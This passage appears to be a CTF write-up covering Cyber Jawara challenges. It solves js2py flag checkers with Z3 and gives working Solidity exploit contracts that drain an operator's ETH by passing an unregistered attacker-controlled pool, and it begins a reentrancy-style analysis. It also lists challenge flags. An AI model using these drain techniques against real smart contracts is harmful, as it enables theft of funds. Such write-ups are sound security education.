        tmp |= (z3_flag[i + j] << (j * 8))
    c.append(tmp)

last_res = z3.If(a[3] + ((((b[5] + b[15]) ^ (c[12] + c[5] - c[28])) ^ c[19]) ^ 1337) == 1634073638, 1, 0)
solver.add(last_res != 0)

last_res = z3.If((b[16] ^ b[7]) ^ (c[2] + c[33] + c[22] + c[8] - 1337) == -892560024 ^ a[8],  1, 0)
solver.add(last_res != 0)

last_res = z3.If(a[2] + (((b[10] + b[2]) ^ (c[3] + c[20])) ^ (c[7] - c[25] + 1337)) == 1767917691, 1, 0)
solver.add(last_res != 0)

last_res = z3.If(a[5] + (((b[14] - b[13] + c[10]) ^ (c[11] - c[29])) ^ (c[13] + 1337)) == 1948741702, 1, 0)
solver.add(last_res != 0)

last_res = z3.If(a[4] + (((b[4] - b[17] + c[1]) ^ (c[16] - c[27] - c[26])) ^ 1337) == 1767849594, 1, 0)
solver.add(last_res != 0)

last_res = z3.If(a[1] - ((b[6] - b[12] + c[18]) ^ (c[4] - c[17]) ^ c[23] ^ 1337) == 1769100975, 1, 0)
solver.add(last_res != 0)

last_res = z3.If(((b[0] ^ (b[1] - c[9])) ^ (c[21] - c[30] + c[32] + 1337)) == a[0] ^ 1635149008, 1, 0) 
solver.add(last_res != 0)

last_res = z3.If(a[6] + ((b[8] - b[9]) ^ (c[31] - c[14] - c[6] - c[35] - 1337)) == 1601459038, 1, 0)
solver.add(last_res != 0)

last_res = z3.If(a[7] + ((b[3] - b[11] - c[15] + c[0] - c[24]) ^ (c[34] - 1337)) == 809005425, 1, 0)
solver.add(last_res != 0)


while solver.check() == z3.sat:
    model = solver.model()
    flag = [model[z3_flag[i]].as_long() for i in range(36)]
    print(bytes(flag).decode())
    solver.add(z3.Or([z3_flag[i] != model[z3_flag[i]] for i in range(36)]))
```

:::flag{label="Flag"}
`CJ{javascript_is_easy_isn't_it_bc80c935}`
:::

<h2 id="javascript-is-easy">Rev/Javascript is Easy🩸</h2>

:::challenge{name="Rev/Javascript is Easy" category="Reverse engineering" points="-" solves="-" result="First blood" author="ryuk" solver="flab · TCP1P × SNI × MAGER" files="chall.py"}
Another `js2py` flag checker, this time unrolled into 40 nested `try / catch / finally` blocks that mutate a shared `counter` before checking against `check2`.

Flag: CJ{36727FE6C43965E7D9F836E2ED1F4C3C0CF02AD8}
:::

In this challenge, we receive a zip file containing a Python file. This challenge is similar to the previous one, using the `js2py` library as a flag checker.

:::note{title="Uppercase hex input constraint"}
Unlike the previous challenge, the input is validated upfront to contain only uppercase hex characters (`0-9A-F`) across :math[40] characters, likely to keep Z3 fast once the 40 blocks are modeled.
:::

Regarding the bytecode, it is divided into 3 parts:

1. Initializing a large target array named `check2`.
2. The encryption process, which I'll explain further.
3. Checking the encrypted input (`check1`) against `check2`.

Parts 1 and 3 are fairly easy to understand, but Part 2 is more challenging. Although Part 2 looks like a repeatable loop, it is unrolled into 40 separate blocks with nested `TRY_CATCH_FINALLY` control flow.

### Inside One Block

```python title="block_snippet.py" folded {151,177,188} collapse={10-65} annotations={188:"Nested TRY_CATCH_FINALLY chains propagate e -> e1 -> e2"} caption="One unrolled encryption block from Part 2 of the js2py tape."
from js2py.internals.opcodes import *

[
LOAD('tmp_inp',),
LOAD_MEMBER_DOT('length',),
STORE('counter',),
POP(),
JUMP(7,),

LABEL(4,), # try 1
    LOAD_UNDEFINED(),
    POP(),
    LOAD('inp',),
    LOAD_NUMBER(14.0,),
    LOAD_MEMBER(),
    LOAD('inp',),
    LOAD_NUMBER(13.0,),
    LOAD_MEMBER(),
    BINARY_OP('+',),
    LOAD('inp',),
    LOAD_NUMBER(35.0,),
    LOAD_MEMBER(),
    BINARY_OP('+',),
THROW(),

NOP(),

LABEL(5,), # catch 1
LOAD_UNDEFINED(),
POP(),
LOAD_NUMBER(0.0,),
STORE('a',),
JUMP(11,),

LABEL(8,), # try 2
LOAD_UNDEFINED(),
LOAD('a',),
LOAD_NUMBER(1.0,),
BINARY_OP('==',),

JUMP_IF_FALSE(12,),
    POP(),
    LOAD('e',),
    LOAD('e',),
    BINARY_OP('+',),
    LOAD('e',),
    BINARY_OP('+',),
    LOAD('e',),
    BINARY_OP('+',),
    THROW(),
    JUMP(13,),
LABEL(12,),
    POP(),
    LOAD('e',),
    LOAD('e',),
    BINARY_OP('+',),
    LOAD('e',),
    BINARY_OP('+',),
    LOAD('e',),
    BINARY_OP('+',),
    LOAD('e',),
    BINARY_OP('+',),
    THROW(),

LABEL(13,),
NOP(),

LABEL(9,), # catch 2
LOAD_UNDEFINED(),
JUMP(17,),

LABEL(14,), # try 3
LOAD_UNDEFINED(),
LOAD('counter',),
LOAD_NUMBER(2.0,),
BINARY_OP('%',),
LOAD_NUMBER(0.0,),
BINARY_OP('==',),
JUMP_IF_FALSE(18,),
    POP(),
    LOAD('e1',),
    STORE_OP('a', '+'),
    POP(),
    LOAD('a',),
    LOAD_NUMBER(2941.0,),
    BINARY_OP('+',),
    THROW(),
    JUMP(19,),
LABEL(18,),
    POP(),
    LOAD('e1',),
    STORE_OP('a', '*'),
    POP(),
    LOAD('a',),
    LOAD_NUMBER(7912.0,),
    BINARY_OP('+',),
    THROW(),

LABEL(19,),
NOP(),

LABEL(15,), # catch 3
LOAD_UNDEFINED(),
POP(),
LOAD_NUMBER(0.0,),
STORE_OP('counter', '+'),
LOAD('counter',),
LOAD_NUMBER(2.0,),
BINARY_OP('%',),
LOAD_NUMBER(1.0,),
BINARY_OP('==',),
JUMP_IF_FALSE(20,),
    POP(),
    LOAD('e2',),
    LOAD_NUMBER(9974.0,),
    BINARY_OP('^',),
    STORE_OP('a', '+'),
    JUMP(21,),
LABEL(20,),
    POP(),
    LOAD('e2',),
    LOAD_NUMBER(2981.0,),
    BINARY_OP('^',),
    STORE_OP('a', '+'),
LABEL(21,),
NOP(),

LABEL(16,), # finally 3
LOAD_UNDEFINED(),
POP(),
LOAD_NUMBER(1.0,),
STORE_OP('counter', '+'),
LOAD('counter',),
LOAD_NUMBER(2.0,),
BINARY_OP('%',),
LOAD_NUMBER(0.0,),
BINARY_OP('==',),
JUMP_IF_FALSE(22,),
    POP(),
    LOAD_NUMBER(8766.0,),
    STORE_OP('a', '*'),
    JUMP(23,),
LABEL(22,),
    POP(),
    LOAD_NUMBER(4639.0,),
    STORE_OP('a', '-'),
LABEL(23,),
NOP(),

LABEL(17,),
TRY_CATCH_FINALLY(14, 15, 'e2', 16, True, 17),

NOP(), # finally 2
LABEL(10,),
LOAD_UNDEFINED(),
POP(),
LOAD_NUMBER(2.0,),
STORE_OP('counter', '+'),
LOAD('counter',),
LOAD_NUMBER(2.0,),
BINARY_OP('%',),
LOAD_NUMBER(0.0,),
BINARY_OP('==',),
JUMP_IF_FALSE(24,),
    POP(),
    LOAD_NUMBER(688.0,),
    STORE_OP('a', '^'),
    JUMP(25,),
LABEL(24,),
    POP(),
    LOAD_NUMBER(1570.0,),
    STORE_OP('a', '^'),
LABEL(25,),
NOP(),

LABEL(11,),
TRY_CATCH_FINALLY(8, 9, 'e1', 10, True, 11),

NOP(),
LABEL(6,), # finally 1
LOAD_UNDEFINED(),
POP(),
LOAD_NUMBER(0.0,),
STORE_OP('counter', '+'),
NOP(),

LABEL(7,),
TRY_CATCH_FINALLY(4, 5, 'e', 6, True, 7),

POP(),
LOAD('check1',),
LOAD('a',),
LOAD_N_TUPLE(1,),
CALL_METHOD_DOT('push',),
JUMP(29,),
LABEL(26,)
]
```

After analyzing the block above, I translated the bytecode back to JavaScript. Every block keeps the exact same `try / catch / finally` skeleton and only swaps the 17 numeric constants.

```javascript title="block.js" {35,38,45,53} collapse={1-32} annotations={35:"throw feeds the sum of three input bytes into nested handlers as e, e1, and e2"}
let counter = tmp_inp.length;

let check1 = [];

// ==== change on every iteration, saved per block ====
let x = 14;
let y = 13;
let z = 35;

let a = 0;
let _a = 1;

let _at1 = 2941;
let _af1 = 7912;

let ctr_add1 = 0;

let _at2 = 9974;
let _af2 = 2981;

let ctr_add2 = 1;

let _at3 = 8766;
let _af3 = 4639;

let ctr_add3 = 2;

let _at4 = 688;
let _af4 = 1570;

let ctr_add4 = 0;
// ===========================================================

try {
    throw inp[x] + inp[y] + inp[z];
} catch (e) {
    try {
        if (a == _a) {
            throw e * 4;
        } else {
            throw e * 5;
        }
    } catch (e1) {
        try {
            if (counter % 2 == 0){
                a += e1;
                throw a + _at1;
            } else {
                a *= e1;
                throw a + _af1;
            }
        } catch (e2) {
            counter += ctr_add1;
            if (counter % 2 == 1) {
                a += e2 ^ _at2;
            } else {
                a += e2 ^ _af2;
            }
        } finally {
            counter += ctr_add2;
            if (counter % 2 == 0) {
                a *= _at3;
            } else {
                a -= _af3;
            }
        }
    } finally {
        counter += ctr_add3;
        if (counter % 2 == 0) {
            a ^= _at4;
        } else {
            a ^= _af4;
        }
    }
} finally {
    counter += ctr_add4;
}
check1.push(a);
```

:::hint{title="Hint: extracting all 40 blocks without doing it by hand"}
Because every block shares the exact same opcode layout, a single regular expression over the formatted `js2py` tape pulls all 17 constants per block automatically.
:::

### POC

As usual, for this kind of flag checker, we can just parse all 40 blocks with regex and pass the constraints to Z3.

```python title="solve.py" folded {189,195,229} collapse={8-177} annotations={189:"counter is tracked in Python because parity branches depend only on constants"} caption="Regex template extraction across all 40 blocks, solved with Z3 over 0-9A-F."
import regex as re
import z3

charset = b"0123456789ABCDEF"

check = eval(open("check.txt", "r").read())
check = list(map(int, check))
expr = re.compile(r"""LOAD_UNDEFINED\(\),
POP\(\),
LOAD\('inp',\),
LOAD_NUMBER\((\d+)\.0,\),
LOAD_MEMBER\(\),
LOAD\('inp',\),
LOAD_NUMBER\((\d+)\.0,\),
LOAD_MEMBER\(\),
BINARY_OP\('\+',\),
LOAD\('inp',\),
LOAD_NUMBER\((\d+)\.0,\),
LOAD_MEMBER\(\),
BINARY_OP\('\+',\),
THROW\(\),
NOP\(\),
LABEL\(\d+,\),
LOAD_UNDEFINED\(\),
POP\(\),
LOAD_NUMBER\((\d+)\.0,\),
STORE\('a',\),
JUMP\(\d+,\),
LABEL\(\d+,\),
LOAD_UNDEFINED\(\),
LOAD\('a',\),
LOAD_NUMBER\((\d+)\.0,\),
BINARY_OP\('==',\),
JUMP_IF_FALSE\(\d+,\),
POP\(\),
LOAD\('e',\),
LOAD\('e',\),
BINARY_OP\('\+',\),
LOAD\('e',\),
BINARY_OP\('\+',\),
LOAD\('e',\),
BINARY_OP\('\+',\),
THROW\(\),
JUMP\(\d+,\),
LABEL\(\d+,\),
POP\(\),
LOAD\('e',\),
LOAD\('e',\),
BINARY_OP\('\+',\),
LOAD\('e',\),
BINARY_OP\('\+',\),
LOAD\('e',\),
BINARY_OP\('\+',\),
LOAD\('e',\),
BINARY_OP\('\+',\),
THROW\(\),
LABEL\(\d+,\),
NOP\(\),
LABEL\(\d+,\),
LOAD_UNDEFINED\(\),
JUMP\(\d+,\),
LABEL\(\d+,\),
LOAD_UNDEFINED\(\),
LOAD\('counter',\),
LOAD_NUMBER\(2\.0,\),
BINARY_OP\('%',\),
LOAD_NUMBER\(0\.0,\),
BINARY_OP\('==',\),
JUMP_IF_FALSE\(\d+,\),
POP\(\),
LOAD\('e1',\),
STORE_OP\('a', '\+'\),
POP\(\),
LOAD\('a',\),
LOAD_NUMBER\((\d+)\.0,\),
BINARY_OP\('\+',\),
THROW\(\),
JUMP\(\d+,\),
LABEL\(\d+,\),
POP\(\),
LOAD\('e1',\),
STORE_OP\('a', '\*'\),
POP\(\),
LOAD\('a',\),
LOAD_NUMBER\((\d+)\.0,\),
BINARY_OP\('\+',\),
THROW\(\),
LABEL\(\d+,\),
NOP\(\),
LABEL\(\d+,\),
LOAD_UNDEFINED\(\),
POP\(\),
LOAD_NUMBER\((\d+)\.0,\),
STORE_OP\('counter', '\+'\),
LOAD\('counter',\),
LOAD_NUMBER\(2\.0,\),
BINARY_OP\('%',\),
LOAD_NUMBER\(1\.0,\),
BINARY_OP\('==',\),
JUMP_IF_FALSE\(\d+,\),
POP\(\),
LOAD\('e2',\),
LOAD_NUMBER\((\d+)\.0,\),
BINARY_OP\('\^',\),
STORE_OP\('a', '\+'\),
JUMP\(\d+,\),
LABEL\(\d+,\),
POP\(\),
LOAD\('e2',\),
LOAD_NUMBER\((\d+)\.0,\),
BINARY_OP\('\^',\),
STORE_OP\('a', '\+'\),
LABEL\(\d+,\),
NOP\(\),
LABEL\(\d+,\),
LOAD_UNDEFINED\(\),
POP\(\),
LOAD_NUMBER\((\d+)\.0,\),
STORE_OP\('counter', '\+'\),
LOAD\('counter',\),
LOAD_NUMBER\(2\.0,\),
BINARY_OP\('%',\),
LOAD_NUMBER\(0\.0,\),
BINARY_OP\('==',\),
JUMP_IF_FALSE\(\d+,\),
POP\(\),
LOAD_NUMBER\((\d+)\.0,\),
STORE_OP\('a', '\*'\),
JUMP\(\d+,\),
LABEL\(\d+,\),
POP\(\),
LOAD_NUMBER\((\d+)\.0,\),
STORE_OP\('a', '-'\),
LABEL\(\d+,\),
NOP\(\),
LABEL\(\d+,\),
TRY_CATCH_FINALLY\(\d+, \d+, 'e2', \d+, True, \d+\),
NOP\(\),
LABEL\(\d+,\),
LOAD_UNDEFINED\(\),
POP\(\),
LOAD_NUMBER\((\d+)\.0,\),
STORE_OP\('counter', '\+'\),
LOAD\('counter',\),
LOAD_NUMBER\(2\.0,\),
BINARY_OP\('%',\),
LOAD_NUMBER\(0\.0,\),
BINARY_OP\('==',\),
JUMP_IF_FALSE\(\d+,\),
POP\(\),
LOAD_NUMBER\((\d+)\.0,\),
STORE_OP\('a', '\^'\),
JUMP\(\d+,\),
LABEL\(\d+,\),
POP\(\),
LOAD_NUMBER\((\d+)\.0,\),
STORE_OP\('a', '\^'\),
LABEL\(\d+,\),
NOP\(\),
LABEL\(\d+,\),
TRY_CATCH_FINALLY\(\d+, \d+, 'e1', \d+, True, \d+\),
NOP\(\),
LABEL\(\d+,\),
LOAD_UNDEFINED\(\),
POP\(\),
LOAD_NUMBER\((\d+)\.0,\),
STORE_OP\('counter', '\+'\),
NOP\(\),
LABEL\(\d+,\),
TRY_CATCH_FINALLY\(\d+, \d+, 'e', \d+, True, \d+\),
POP\(\),
LOAD\('check1',\),
LOAD\('a',\),
LOAD_N_TUPLE\(1,\),
CALL_METHOD_DOT\('push',\),
JUMP\(\d+,\),
LABEL\(\d+,\),""")

buff = open("chall-ordered.py", "r").read()

m = expr.findall(buff)
assert m

solver = z3.Solver()
z3_flag = [z3.BitVec(f"z3_flag_{i}", 32) for i in range(40)]
for i in range(len(z3_flag)):
    solver.add(z3.Or([z3_flag[i] == c for c in charset]))

counter = 40
    
    
for i in range(len(m)):
    x, y, z, a, _a, _at1, _af1, ctr_add1, _at2, _af2, ctr_add2, _at3, _af3,  ctr_add3, _at4, _af4, ctr_add4_arr = map(int, m[i])
    
    e = z3_flag[x] + z3_flag[y] + z3_flag[z]
    
    if a == _a:
        e1 = e * 4
    else:
        e1 = e * 5
    
    if counter % 2 == 0:
        a += e1
        e2 = a + _at1
    else:
        a *= e1
        e2 = a + _af1
    
    counter += ctr_add1
    if counter % 2 == 1:
        a += e2 ^ _at2
    else:
        a += e2 ^ _af2
    
    counter += ctr_add2
    if counter % 2 == 0:
        a *= _at3
    else:
        a -= _af3
    
    counter += ctr_add3
    if counter % 2 == 0:
        a ^= _at4
    else:
        a ^= _af4
    
    counter += ctr_add4_arr
    
    solver.add(a == check[i])

assert solver.check() == z3.sat
model = solver.model()
flag = "".join([chr(model[z3_flag[i]].as_long()) for i in range(40)])
print(f"CJ{{{flag}}}")
```

:::flag{label="Flag"}
CJ{36727FE6C43965E7D9F836E2ED1F4C3C0CF02AD8}
:::

<h2 id="intro-to-eth">Blockchain/Intro to ETH</h2>

:::challenge{name="Blockchain/Intro to ETH" category="Blockchain" points="-" solves="-" result="Solved" author="Chovid99" solver="flab · TCP1P × SNI × MAGER" files="Setup.sol"}
The setup only needs one `solve(bytes)` transaction with the expected password bytes; verifying `isSolved()` finishes it.

Flag: CJ{m0mMy_I_s0lv3d_bL0cKch41n_ch4ll3ng3zZ}
:::

In this challenge, we only get a single Solidity file attachment: `Setup.sol`. As said in the chall name, it is just a simple challenge introducing the Blockchain category. We just call `solve(bytes)` and pass the password bytes in the transaction to solve the challenge.

:::tip{title="Checking state with Foundry cast"}
Send the transaction with `cast send` and confirm with `cast call` using `"isSolved()(bool)"`. Passing the return type `(bool)` makes `cast` decode the 32-byte ABI word directly to `true`.
:::

```console title="cast.sh" caption="Transaction receipt and decoded isSolved()(bool) verification from Foundry cast."
$ cast send --private-key <PRIVATE_KEY> --rpc-url <RPC_URL> <SETUP_ADDR> "solve(bytes)" "0x434a5f494e5445524e4154494f4e414c5f323032342d34384f5649443939"
blockNumber          2
gasUsed              44557
status               1 (success)
$ cast call --private-key <PRIVATE_KEY> --rpc-url <RPC_URL> <SETUP_ADDR> "isSolved()(bool)"
true
```

:::flag{label="Flag"}
CJ{m0mMy_I_s0lv3d_bL0cKch41n_ch4ll3ng3zZ}
:::

<h2 id="nusantara-fortune-pool">Blockchain/Nusantara Fortune Pool🩸</h2>

:::challenge{name="Blockchain/Nusantara Fortune Pool" category="Blockchain" points="-" solves="-" result="First blood" author="Chovid99" solver="flab · TCP1P × SNI × MAGER" files="Setup.sol,NusantaraFortuneOperator.sol,NusantaraFortunePool.sol,Ownable.sol"}
`claimPoolReward` only checks `_fortunePools[poolId]` in its `else if` branch. Passing an unregistered pool hits the `if` branch instead and lets a custom contract return the operator's entire balance.

Flag: CJ{lm40o0_I_C4n_f0oL_th3_nUs4nt4Ra_f0r7un33z_p00olzZz}
:::

In this challenge, we get 3 main Solidity files, and 1 file is just an extension from Foundry (`Ownable.sol`).

Firstly, we look into `Setup.sol`: the objective of the chall is to make the operator's balance `0` (drained). To achieve that, we check every place where the operator contract can transfer ETH out.

```solidity title="NusantaraFortuneOperator.sol" {93-96,102} collapse={1-46} annotations={95:"_lastVerified[poolId] is 0 for an unregistered pool, so execution enters the if branch and skips this check"}
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

import "./NusantaraFortunePool.sol";
import "./Ownable.sol";

contract NusantaraFortuneOperator is Ownable {
    mapping(bytes32 => address) private _fortunePools;
    mapping(bytes32 => uint256) private _lastVerified;

    // Deploy a new NusantaraFortunePool
    function deployNewPool(uint256 _rewardPercentage) external onlyOwner returns (bytes32, address) {
        NusantaraFortunePool newPool = new NusantaraFortunePool(_rewardPercentage);
        bytes32 poolId = keccak256(abi.encodePacked(address(newPool)));
        require(_fortunePools[poolId] == address(0), "Pool exist");
        _fortunePools[poolId] = address(newPool);
        return (poolId, address(newPool));
    }

    function activatePool(bytes32 poolId, address pool) external onlyOwner {
        require(keccak256(abi.encodePacked(pool)) == poolId, "Pool ID mismatch");
        require(_fortunePools[poolId] == address(pool), "Pool ID mismatch");
        NusantaraFortunePool fortunePool = NusantaraFortunePool(pool);
        require(!fortunePool.getStatus(), "Pool is already active");
        fortunePool.activate();
    }

    function deactivatePool(bytes32 poolId, address pool) external onlyOwner {
        require(keccak256(abi.encodePacked(pool)) == poolId, "Pool ID mismatch");
        require(_fortunePools[poolId] == address(pool), "Pool ID mismatch");
        NusantaraFortunePool fortunePool = NusantaraFortunePool(pool);
        require(fortunePool.getStatus(), "Pool is already non-active");
        fortunePool.deactivate();
    }

    // Verify the pool periodically by ensuring it is active
    function verifyPool(bytes32 poolId, address pool) external {
        require(keccak256(abi.encodePacked(pool)) == poolId, "Pool ID mismatch");
        require(_fortunePools[poolId] == address(pool), "Pool ID mismatch");

        if (_lastVerified[poolId] == 0 || _lastVerified[poolId] + 1 days < block.timestamp) {
            require(_verifyPool(poolId, pool), "Pool is not active, please ask admin to activate");
        }

        _lastVerified[poolId] = block.timestamp;
    }

    // Withdraw staked amount from a specific pool
    function withdrawStaked(bytes32 poolId, address pool) external {
        require(keccak256(abi.encodePacked(pool)) == poolId, "Pool ID mismatch");

        // Disallow verification on-the-fly in order to:
        // - Discourage user from withdrawing their money from our pool for the sake of retention.
        // - Encourage user to either contribute or claim reward for user retention.
        require(_lastVerified[poolId] == 0 || _lastVerified[poolId] + 1 days >= block.timestamp, "Pool isn't verified yet");

        NusantaraFortunePool fortunePool = NusantaraFortunePool(pool);
        
        // Call the pool to unstake and get the staked amount
        uint256 stakedAmount = fortunePool.unstake(msg.sender);
        
        // Transfer the staked amount back to the user
        (bool success, ) = msg.sender.call{value: stakedAmount}("");
        require(success, "Staked amount transfer failed");
    }

    // Stake Ether into a specific pool
    function contributeToPool(bytes32 poolId, address pool) external payable {
        require(keccak256(abi.encodePacked(pool)) == poolId, "Pool ID mismatch");

        // Verify pool on-the-fly in order to:
        // - Encourage user to contribute more to the pool.
        if (_lastVerified[poolId] == 0 || _lastVerified[poolId] + 1 days < block.timestamp) {
            require(_verifyPool(poolId, pool), "Pool is not active, please ask admin to activate");
        } else if (_fortunePools[poolId] != pool) {
            revert("Pool does not exist");
        }

        require(msg.value > 0, "Cannot stake 0");

        // Stake directly into the NusantaraFortunePool
        NusantaraFortunePool fortunePool = NusantaraFortunePool(pool);
        fortunePool.stake(msg.sender, msg.value, msg.sender == owner());
    }

    // Claim reward from a specific pool
    function claimPoolReward(bytes32 poolId, address pool) external {
        require(keccak256(abi.encodePacked(pool)) == poolId, "Pool ID mismatch");

        // Verify pool on-the-fly in order to:
        // - Encourage user to claim reward for retention.
        // - Encourage user to contribute more due to the claimed reward.
        if (_lastVerified[poolId] == 0 || _lastVerified[poolId] + 1 days < block.timestamp) {
            require(_verifyPool(poolId, pool), "Pool is not active, please ask admin to activate");
        } else if (_fortunePools[poolId] == address(0)) {
            revert("Pool does not exist");
        }

        NusantaraFortunePool fortunePool = NusantaraFortunePool(pool);
        
        // Call the pool to distribute the reward
        uint256 reward = fortunePool.distributeReward(msg.sender);
        
        // Transfer the reward to the user
        (bool success, ) = msg.sender.call{value: reward}("");
        require(success, "Reward transfer failed");
    }

    // Internal function to verify and get the pool status
    function _verifyPool(bytes32 poolId, address pool) internal view returns (bool) {
        return NusantaraFortunePool(pool).getStatus();
    }

    // Fallback function to accept Ether
    receive() external payable {}
}
```

### Vulnerability Analysis

Looking at the code, ETH only leaves the operator in `withdrawStaked` and `claimPoolReward`.

When checking `claimPoolReward`, it doesn't have a cap by itself, so you might think about claiming repeatedly until the operator balance hits `0`. The problem is that legitimate rewards are too small, so gas fees would cost more than the ETH we extract. That route is not feasible.

Comparing `contributeToPool` and `claimPoolReward`, both validate `poolId` with the same `if / else if` structure. During the CTF, I read an [article](https://metana.io/blog/common-solidity-security-vulnerabilities-how-to-avoid-them) mentioning [Uninitialized Storage Pointers](https://swcregistry.io/docs/SWC-109/) and initially assumed `_fortunePools` might bypass the `address(0)` check for a similar reason.

:::figure{src="/images/writing/cyber-jawara/SyvHrR2ekx.webp" alt="Article screenshot claiming Solidity mappings can hold uninitialized non-zero values." caption="The Metana article snippet that led to my initial assumption during the CTF." credit="Source: Metana blog · 612×536" width=612 height=536 pins="1,15,96,17:Article warns on uninitialized mapping pointers;2,76,95,23:Behavior no longer applies in Solidity >= 0.5.0"}
:::

:::warning{title="Author correction: not SWC-109"}
Actually, Solidity versions `>= 0.5.0` are no longer vulnerable to uninitialized storage pointers, and mappings always default to zero. It works because `_lastVerified[poolId]` is `0`, so execution enters the first `if` branch (`_verifyPool`) and never evaluates the `else if (_fortunePools[poolId] == address(0))` check (`NusantaraFortuneOperator.sol`, lines 92–97).
:::

:::margin{id="why-one-tx" label="Why 1 tx drains it"}
Inside `AttackerPool.distributeReward`, `msg.sender` is the operator contract, so returning `msg.sender.balance` drains it all in one call.
:::

For the exploit, the main idea is deploying our own `AttackerPool` whose `getStatus()` returns `true` and passing it into `claimPoolReward` with `poolId = keccak256(abi.encodePacked(address(attackerPool)))`. Because `_verifyPool` only calls `pool.getStatus()` and never checks whether `pool` is registered in `_fortunePools`, our custom `distributeReward` can return `msg.sender.balance`:ref[why-one-tx] and drain the operator immediately.

### POC

:::tabs{title="AttackerPool.sol and Exploit.sol"}
```solidity title="AttackerPool.sol" note="why-one-tx" {40-42} collapse={1-37} annotations={41:"msg.sender is the operator contract, so this returns its entire ETH balance"}
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

import "./Ownable.sol";

contract AttackerPool is Ownable {
    mapping(address => uint256) public stakes;
    mapping(address => bool) public hasStaked;
    mapping(address => uint256) public rewards;
    uint256 public rewardPercentage;
    uint256 public constant MAX_REWARD_PERCENTAGE = 4; // 4% max reward
    bool public isActive;

    constructor() {
        rewardPercentage = 100;
        isActive = false;
    }

    // Function to activate the pool
    function activate() external onlyOwner {
        isActive = true;
    }

    // Function to deactivate the pool
    function deactivate() external onlyOwner {
        isActive = false;
    }

    // Stake Ether into the pool
    function stake(address user, uint256 amount, bool isRealOwner) external payable onlyOwner {
        require(isActive, "Pool is not active");
        require(amount > 0, "Cannot stake 0");
        require(isRealOwner || amount <= 1_000_000, "Cannot stake more than 1_000_000 ether");
        require(!hasStaked[user], "Already staked");
        stakes[user] = amount;
        hasStaked[user] = true;
    }

    // Calculate reward without transferring
    function distributeReward(address user) external onlyOwner returns (uint256) {
        return msg.sender.balance;
    }

    // Unstake and return the staked amount
    function unstake(address user) external onlyOwner returns (uint256) {
        require(isActive, "Pool is not active");
        require(stakes[user] > 0, "No stake found");
        
        uint256 stakedAmount = stakes[user];
        stakes[user] = 0;
        
        return stakedAmount;
    }

    // Get the reward for a user, can be called by anyone
    function getReward(address user) external view returns (uint256) {
        return rewards[user];
    }

    // Get the status of the pool
    function getStatus() external view returns (bool) {
        return isActive;
    }
}
```

```solidity title="Exploit.sol" {27-29}
// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.13;

import {NusantaraFortunePool} from "../src/NusantaraFortunePool.sol";
import {Setup} from "../src/Setup.sol";
import {NusantaraFortuneOperator} from "../src/NusantaraFortuneOperator.sol";
import {AttackerPool} from "../src/AttackerPool.sol";

contract Exploit {
    Setup setup;
    NusantaraFortuneOperator operator;
    NusantaraFortunePool pool;
    uint256 much = 1_000_000;

    event Log(uint256 balance);

    constructor(address _setup) payable {
        setup = Setup(_setup);
        operator = setup.operator();
        pool = NusantaraFortunePool(setup.poolF());
    }

    function run() public {
        AttackerPool attackerPool = new AttackerPool();
        bytes32 attackerPoolId = keccak256(abi.encodePacked(address(attackerPool)));

        attackerPool.activate();
        attackerPool.transferOwnership(address(operator));
        operator.claimPoolReward(attackerPoolId, address(attackerPool));
        require(setup.isSolved(), "Not solved");
    }

    receive() external payable {}
}
```
:::

:::flag{label="Flag"}
CJ{lm40o0_I_C4n_f0oL_th3_nUs4nt4Ra_f0r7un33z_p00olzZz}
:::

<h2 id="brothers-exchange">Blockchain/The Brothers Exchange🩸</h2>

:::challenge{name="Blockchain/The Brothers Exchange" category="Blockchain" points="-" solves="-" result="First blood" author="Chovid99" solver="flab · TCP1P × SNI × MAGER" files="Setup.sol,WicaksonoETF.sol,BudiExchange.sol,GoodCoin.sol"}
`WicaksonoETF` guards `withdrawShares` with `nonReentrant` and a 10-week timer, but burning before computing the reward and tracking `lastBuyTimestamp` on `buyShares` alone lets a transfer recipient drain the entire 10 ETH reward pool.

Flag: CJ{s0_w31rdz_th4t_mY_r3enTranCy_gu4rdz_n0t_w0rk1ngzZz}
:::

In this challenge, we get 4 important Solidity files; the other files are just standard Foundry/OpenZeppelin extensions. The objective in `Setup.sol` is to make the `player` ETH balance at least `0.98 ether` and their `goodCoin` balance at least `0.98 ether`.

### Target Contracts

:::tabs{title="Setup.sol, WicaksonoETF.sol, and BudiExchange.sol"}
```solidity title="Setup.sol" {32-34}
// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.0;

import "./BudiExchange.sol";
import "./GoodCoin.sol";
import "./WicaksonoETF.sol";

contract Setup {
    BudiExchange public budiExchange;
    GoodCoin public goodCoin;
    WicaksonoETF public wicaksonoETF;

    address player;

    constructor() payable {
        goodCoin = new GoodCoin();
        wicaksonoETF = new WicaksonoETF();
        budiExchange = new BudiExchange(address(goodCoin), address(wicaksonoETF));

        // Mint some initial GoodCoin for the BudiExchange
        goodCoin.mint(address(budiExchange), 2 ether);

        // Fund some initial reward for WicaksonoETF
        wicaksonoETF.fundReward{value: 10 ether}();
    }

    function setPlayer() external {
        require(player == address(0), "Player has been set");
        player = msg.sender;
    }

    function isSolved() external view returns (bool) {
        return goodCoin.balanceOf(player) >= 0.98 ether && player.balance >= 0.98 ether;
    }
}
```

```solidity title="WicaksonoETF.sol" {37,40,46,48} annotations={40:"Transfer recipients never trigger buyShares, so lastBuyTimestamp[msg.sender] stays 0"}
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

import "./ERC20.sol";
import "./ReentrancyGuard.sol";
import "./Ownable.sol";

contract WicaksonoETF is ERC20, ReentrancyGuard, Ownable {
    uint256 public amountManaged;
    uint256 public feeReceived;
    uint256 public constant FEE_PERCENTAGE = 1; // 1% fee
    uint256 public totalReward;
    mapping(address => uint256) public lastBuyTimestamp;

    constructor() ERC20("WicaksonoETF", "WETF", 18) Ownable(msg.sender) {}

    event amountMoney(uint256 amount);

    function buyShares() external payable {
        require(msg.value > 0, "Must send ETH to buy shares");

        uint256 fee = (msg.value * FEE_PERCENTAGE) / 100;
        uint256 amountAfterFee = msg.value - fee;

        feeReceived += fee;
        amountManaged += amountAfterFee;

        uint256 sharesToMint = calculateShares(amountAfterFee);
        _mint(msg.sender, sharesToMint);
        lastBuyTimestamp[msg.sender] = block.timestamp;
    }

    function withdrawShares(uint256 amount) external nonReentrant {
        require(amount > 0, "Amount must be greater than 0");
        require(balanceOf[msg.sender] >= amount, "Insufficient balance");
        uint256 ethToReturn = (amount * amountManaged) / totalSupply;
